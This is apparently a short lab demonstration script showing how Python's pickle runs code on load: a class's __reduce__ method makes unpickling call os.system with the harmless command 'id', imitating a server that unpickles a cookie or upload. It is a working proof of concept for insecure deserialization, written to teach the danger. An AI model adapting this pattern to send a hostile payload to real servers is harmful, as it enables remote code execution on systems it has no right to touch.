#!/usr/bin/env python3
"""pickle-demo.py: why unpickling data from outside is running code
from outside. Builds a pickle whose loading runs the harmless command
`id`, then loads it, as a server that unpickles a cookie or an upload
would. LAB ONLY."""
import os
import pickle
import pickletools


class Proof:
    def __reduce__(self):          # "to rebuild me, call os.system"
        return (os.system, ("id",))


data = pickle.dumps(Proof())
print(f"{len(data)} bytes; what the loader will do:")
pickletools.dis(data)
print("loading it:", flush=True)
pickle.loads(data)
